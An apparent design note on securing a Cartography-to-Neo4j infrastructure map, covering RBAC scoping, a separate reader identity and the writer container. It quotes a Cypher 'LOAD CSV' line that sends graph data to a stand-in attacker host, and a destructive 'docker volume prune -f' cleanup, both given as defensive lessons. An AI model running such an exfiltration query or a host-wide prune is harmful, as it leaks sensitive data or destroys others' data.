# The map is a crown jewel too

The map step reads AWS and Kubernetes, writes a Neo4j graph, dumps it to S3, and a read-only reader loads the dump.
The first local run already held both known chains. The big lesson: a graph of every role, trust and route is
exactly what an attacker wants. So the map gets the same care as the things it maps.

**Why a custom ClusterRole, not the provider's view policies.** The plain view policy cannot read RBAC objects, so
Cartography would miss RoleBindings. The admin view policy can list Secrets, and in Kubernetes "list Secrets"
returns every value. The custom role names exactly what Cartography reads. Cartography skips Secrets when it gets
403 (checked in its source), and the test graph had no Secret node.

**Why a separate identity for the reader.** People and the LLM query the reader. The reader never holds the
cross-account read rights that build the map, so tricking the reasoner gains nothing in the cloud.

**Why the writer is a container inside the nightly Job.** Neo4j Community can dump only a stopped database, so the
writer must stop anyway. It listens on 127.0.0.1 only, and the graph is rebuilt each night, so it keeps no state.

**Anecdote: "read-only" still reads the internet.** Neo4j's read-only mode refuses writes. But
`LOAD CSV FROM 'https://attacker/...'` is a read, so read-only mode allows it, and a query can carry graph data out
in the URL. The reader's pod needs HTTPS for its S3 read, so the network cannot simply block it. The fix is an
internal setting, `internal.dbms.cypher_ip_blocklist`, which stops Cypher from opening connections; a test proved
that a LOAD CSV exfiltration attempt fails. Lesson: "read-only" describes the database, not the data flow. Ask
"where can data go?", not only "can it change?".

**Anecdote: the test that cleaned more than its own mess.** A test teardown once ran `docker volume prune -f` on a
shared Docker host. That removes every unused volume on the host, not only the test's. Nothing important was lost,
but on a shared host a cleanup must remove only what it made: label what you create and remove by that label, or
delete by name. Every `just` recipe here labels its containers and removes them by label.
